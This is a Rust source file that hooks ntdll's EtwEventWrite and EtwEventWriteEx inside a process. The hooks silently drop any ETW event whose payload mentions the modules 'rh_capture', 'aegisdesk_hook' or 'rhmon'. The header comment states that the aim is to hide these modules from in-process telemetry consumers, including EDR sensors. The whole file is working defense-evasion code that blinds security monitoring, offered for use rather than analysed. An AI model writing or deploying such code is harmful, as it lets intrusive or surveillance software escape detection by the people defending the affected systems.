//! Drop ETW events raised by *this* process that name our module.
//!
//! Corrections vs. the original sketch: `ntdll!EtwEventWrite` does **not** take a
//! provider `GUID*` — its real signature is
//! `(REGHANDLE, PCEVENT_DESCRIPTOR, UCHAR Level, ULONGLONG MatchAnyKeyword,
//! ULONGLONG MatchAllKeyword, ULONG EventDataCount, PEVENT_DATA_DESCRIPTOR)`,
//! and `EtwEventWriteEx` appends `(ULONG Flags, LPCGUID ActivityId,
//! LPCGUID RelatedActivityId)`. Hooking it with a 5-arg GUID signature would call
//! the original through a mismatched prototype and corrupt arguments. Provider
//! GUIDs are not visible at this layer at all (the descriptor carries
//! Id/Opcode/Task/Keyword), so filtering is done on the event payload: an event
//! is dropped only when a data descriptor contains our module name (UTF-16LE, as
//! ETW string fields are written, or ASCII). Kernel-generated ImageLoad events
//! are emitted in the kernel and are not suppressible from user mode — this hook
//! covers the target process's own ETW writes only, which is the telemetry an
//! in-process consumer (or an EDR sensor in this process) would see.

use std::sync::OnceLock;
use windows::core::{GUID, PCSTR};
use windows::Win32::System::Diagnostics::Etw::{EVENT_DATA_DESCRIPTOR, EVENT_DESCRIPTOR, REGHANDLE};
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

type EtwWrite = unsafe extern "system" fn(REGHANDLE, *const EVENT_DESCRIPTOR, u8, u64, u64, u32, *const EVENT_DATA_DESCRIPTOR) -> u32;
type EtwWriteEx = unsafe extern "system" fn(
    REGHANDLE,
    *const EVENT_DESCRIPTOR,
    u8,
    u64,
    u64,
    u32,
    *const EVENT_DATA_DESCRIPTOR,
    u32,
    *const GUID,
    *const GUID,
) -> u32;

static ORIG: OnceLock<EtwWrite> = OnceLock::new();
static ORIG_EX: OnceLock<EtwWriteEx> = OnceLock::new();

const NEEDLES_WIDE: &[&str] = &["rh_capture", "aegisdesk_hook", "rhmon"];
const NEEDLES_ASCII: &[&[u8]] = &[b"rh_capture", b"aegisdesk_hook", b"rhmon"];

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && haystack.len() >= needle.len() && haystack.windows(needle.len()).any(|w| w == needle)
}

fn mentions_ours(count: u32, data: *const EVENT_DATA_DESCRIPTOR) -> bool {
    if count == 0 || count > 64 || data.is_null() {
        return false;
    }
    // SAFETY: `data` is the caller's descriptor array for the duration of the call;
    // each payload pointer/size is likewise owned by the caller. Bounds are checked
    // before dereferencing so a malformed descriptor cannot fault the detour.
    unsafe {
        let descs = std::slice::from_raw_parts(data, count as usize);
        for d in descs {
            if d.Ptr == 0 || d.Size == 0 || d.Size > 2048 {
                continue;
            }
            let buf = std::slice::from_raw_parts(d.Ptr as *const u8, d.Size as usize);
            for n in NEEDLES_WIDE {
                let wide: Vec<u8> = n.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
                if contains(buf, &wide) {
                    return true;
                }
            }
            let lower: Vec<u8> = buf.iter().map(|b| b.to_ascii_lowercase()).collect();
            if NEEDLES_ASCII.iter().any(|n| contains(&lower, n)) {
                return true;
            }
        }
    }
    false
}

unsafe extern "system" fn hook(
    reg: REGHANDLE,
    desc: *const EVENT_DESCRIPTOR,
    level: u8,
    any_kw: u64,
    all_kw: u64,
    count: u32,
    data: *const EVENT_DATA_DESCRIPTOR,
) -> u32 {
    if mentions_ours(count, data) {
        return 0; // ERROR_SUCCESS: event dropped
    }
    match ORIG.get() {
        Some(orig) => orig(reg, desc, level, any_kw, all_kw, count, data),
        None => 0,
    }
}

unsafe extern "system" fn hook_ex(
    reg: REGHANDLE,
    desc: *const EVENT_DESCRIPTOR,
    level: u8,
    any_kw: u64,
    all_kw: u64,
    count: u32,
    data: *const EVENT_DATA_DESCRIPTOR,
    flags: u32,
    activity: *const GUID,
    related: *const GUID,
) -> u32 {
    if mentions_ours(count, data) {
        return 0;
    }
    match ORIG_EX.get() {
        Some(orig) => orig(reg, desc, level, any_kw, all_kw, count, data, flags, activity, related),
        None => 0,
    }
}

pub fn suppress() {
    unsafe {
        let Ok(ntdll) = GetModuleHandleA(PCSTR(c"ntdll.dll".as_ptr() as *const u8)) else { return };
        if let Some(f) = GetProcAddress(ntdll, PCSTR(c"EtwEventWrite".as_ptr() as *const u8)) {
            let _ = ORIG.set(std::mem::transmute::<unsafe extern "system" fn() -> isize, EtwWrite>(f));
            crate::hooks::patch_pointer(f as usize, hook as *const () as usize);
        }
        if let Some(f) = GetProcAddress(ntdll, PCSTR(c"EtwEventWriteEx".as_ptr() as *const u8)) {
            let _ = ORIG_EX.set(std::mem::transmute::<unsafe extern "system" fn() -> isize, EtwWriteEx>(f));
            crate::hooks::patch_pointer(f as usize, hook_ex as *const () as usize);
        }
    }
}
